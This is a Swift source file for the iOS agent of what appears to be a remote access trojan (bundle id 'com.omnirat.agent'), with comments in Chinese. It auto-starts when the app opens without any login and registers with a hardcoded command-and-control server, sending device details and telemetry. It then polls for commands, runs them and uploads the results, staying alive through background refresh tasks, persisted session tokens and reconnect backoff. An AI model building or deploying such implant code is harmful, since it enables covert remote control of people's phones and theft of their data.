import Foundation
import UIKit
import BackgroundTasks

struct HttpError: LocalizedError {
    let code: Int
    var errorDescription: String? { "HTTP \(code)" }
}

@MainActor
final class Agent: ObservableObject {
    static let refreshTaskId = "com.omnirat.agent.refresh"

    @Published var c2: String {
        didSet { UserDefaults.standard.set(c2, forKey: "agent.c2") }
    }
    @Published var token: String {
        didSet { UserDefaults.standard.set(token, forKey: "agent.token") }
    }
    @Published var running = false
    @Published var status = "未启动"
    @Published var phase = "stopped"
    @Published var lastResult = ""

    private var task: Task<Void, Never>?
    private var deviceId = ""
    private var deviceToken = ""
    private var pending: [[String: Any]] = []
    private var backoffSeconds: UInt64 = 2

    init() {
        c2 = UserDefaults.standard.string(forKey: "agent.c2") ?? "https://c2.26576.uk"
        token = UserDefaults.standard.string(forKey: "agent.token") ?? "demo"
        BGTaskScheduler.shared.register(forTaskWithIdentifier: Agent.refreshTaskId, using: nil) { [weak self] bgTask in
            guard let refresh = bgTask as? BGAppRefreshTask else {
                bgTask.setTaskCompleted(success: false)
                return
            }
            Task { @MainActor in
                guard let self = self else {
                    refresh.setTaskCompleted(success: false)
                    return
                }
                self.scheduleRefresh()
                let work = Task { await self.backgroundTick() }
                refresh.expirationHandler = { work.cancel() }
                await work.value
                refresh.setTaskCompleted(success: true)
            }
        }
    }

    private var autoStarted = false

    /// 打开 App 即自动上线 (无需登录/填写, 与 Android 被控端一致)。
    func autoStart() {
        guard !autoStarted else { return }
        autoStarted = true
        start()
    }

    func toggle() {
        if running { stop() } else { start() }
    }

    func start() {
        guard !running else { return }
        running = true
        phase = "connecting"
        backoffSeconds = 2
        status = "正在连接 " + c2
        let base = c2.trimmingCharacters(in: CharacterSet(charactersIn: "/"))
        let tok = token
        // 会话令牌恢复: 上次 checkin 的 device_id / device_token 仍在且 C2 未变时直接续用
        let d = UserDefaults.standard
        if d.string(forKey: "agent.sc2") == base,
           let sid = d.string(forKey: "agent.sid"), !sid.isEmpty,
           let stok = d.string(forKey: "agent.stoken"), !stok.isEmpty {
            deviceId = sid
            deviceToken = stok
        } else {
            deviceId = ""
            deviceToken = ""
        }
        pending = []
        // 系统级保活: 交给 BGTaskScheduler 定期唤醒 (不自建守护循环)
        scheduleRefresh()
        task = Task { [weak self] in
            await self?.loop(base: base, token: tok)
        }
    }

    func stop() {
        task?.cancel()
        task = nil
        running = false
        phase = "stopped"
        deviceId = ""
        deviceToken = ""
        pending = []
        backoffSeconds = 2
        status = "已停止"
    }

    private func saveSession(_ base: String) {
        let d = UserDefaults.standard
        d.set(deviceId, forKey: "agent.sid")
        d.set(deviceToken, forKey: "agent.stoken")
        d.set(base, forKey: "agent.sc2")
    }

    private func clearSession() {
        let d = UserDefaults.standard
        d.removeObject(forKey: "agent.sid")
        d.removeObject(forKey: "agent.stoken")
        d.removeObject(forKey: "agent.sc2")
    }

    /// 心跳 + 重连状态机: connecting -> online <-> reconnecting -> stopped (指数退避 + 抖动 2s..30s)。
    private func loop(base: String, token: String) async {
        while !Task.isCancelled {
            do {
                if deviceId.isEmpty {
                    var body = Ops.deviceSummary()
                    body["platform"] = "ios"
                    body["token"] = token
                    body["proto"] = 1
                    body["caps"] = Ops.caps
                    body["telemetry"] = Ops.telemetry()
                    let res = try await post(base + "/api/v1/checkin", body, timeout: 15)
                    deviceId = res["device_id"] as? String ?? ""
                    deviceToken = res["device_token"] as? String ?? ""
                    pending = []
                    saveSession(base)
                    backoffSeconds = 2
                    phase = "online"
                    status = "已上线 " + deviceId
                    scheduleRefresh()
                    continue
                }
                let body: [String: Any] = [
                    "device_id": deviceId, "device_token": deviceToken, "results": pending,
                    "telemetry": Ops.telemetry(), "wait": 15,
                ]
                pending = []
                let res = try await post(base + "/api/v1/poll", body, timeout: 40)
                backoffSeconds = 2
                phase = "online"
                status = "在线 " + deviceId
                await runCommands(res)
            } catch {
                if Task.isCancelled { break }
                if let he = error as? HttpError, he.code == 401 {
                    // 设备会话令牌失效: 清掉本地会话, 下一轮重新 checkin
                    deviceId = ""
                    deviceToken = ""
                    pending = []
                    clearSession()
                }
                phase = "reconnecting"
                status = "重连中… " + error.localizedDescription
                let jitter = Double.random(in: 0.5...1.0)
                let delay = UInt64(Double(backoffSeconds) * jitter * 1_000_000_000)
                try? await Task.sleep(nanoseconds: delay)
                backoffSeconds = min(backoffSeconds * 2, 30)
            }
        }
    }

    func scheduleRefresh() {
        let req = BGAppRefreshTaskRequest(identifier: Agent.refreshTaskId)
        req.earliestBeginDate = Date(timeIntervalSinceNow: 15 * 60)
        try? BGTaskScheduler.shared.submit(req)
    }

    /// BGAppRefreshTask 唤醒后执行一次短心跳 (wait=0 的 poll), 处理积压指令。
    func backgroundTick() async {
        let base = c2.trimmingCharacters(in: CharacterSet(charactersIn: "/"))
        let tok = token
        do {
            if deviceId.isEmpty {
                var body = Ops.deviceSummary()
                body["platform"] = "ios"
                body["token"] = tok
                body["proto"] = 1
                body["caps"] = Ops.caps
                body["telemetry"] = Ops.telemetry()
                let res = try await post(base + "/api/v1/checkin", body, timeout: 15)
                deviceId = res["device_id"] as? String ?? ""
                deviceToken = res["device_token"] as? String ?? ""
                pending = []
                saveSession(base)
                lastResult = "后台心跳: checkin " + (deviceId.isEmpty ? "失败" : "OK")
            } else {
                let body: [String: Any] = [
                    "device_id": deviceId, "device_token": deviceToken, "results": pending,
                    "telemetry": Ops.telemetry(), "wait": 0,
                ]
                pending = []
                let res = try await post(base + "/api/v1/poll", body, timeout: 20)
                await runCommands(res)
                lastResult = "后台心跳: poll OK"
            }
        } catch {
            if let he = error as? HttpError, he.code == 401 {
                deviceId = ""
                deviceToken = ""
                pending = []
                clearSession()
            }
            lastResult = "后台心跳失败: " + error.localizedDescription
        }
    }

    private func runCommands(_ res: [String: Any]) async {
        let cmds = res["commands"] as? [[String: Any]] ?? []
        for c in cmds {
            let op = c["op"] as? String ?? ""
            let args = c["args"] as? [String: Any] ?? [:]
            var r = await Ops.execute(op: op, args: args)
            r["cmd_id"] = c["id"] as? String ?? ""
            pending.append(r)
            let okFlag = r["ok"] as? Bool == true
            lastResult = op + ": " + (okFlag ? "OK" : (r["error"] as? String ?? "FAIL"))
        }
    }

    private func post(_ url: String, _ body: [String: Any], timeout: TimeInterval) async throws -> [String: Any] {
        guard let u = URL(string: url) else { throw URLError(.badURL) }
        var req = URLRequest(url: u)
        req.httpMethod = "POST"
        req.timeoutInterval = timeout
        req.setValue("application/json; charset=utf-8", forHTTPHeaderField: "Content-Type")
        req.httpBody = try JSONSerialization.data(withJSONObject: body)
        let (data, resp) = try await URLSession.shared.data(for: req)
        guard let http = resp as? HTTPURLResponse else { throw URLError(.badServerResponse) }
        guard (200..<300).contains(http.statusCode) else { throw HttpError(code: http.statusCode) }
        return (try JSONSerialization.jsonObject(with: data)) as? [String: Any] ?? [:]
    }
}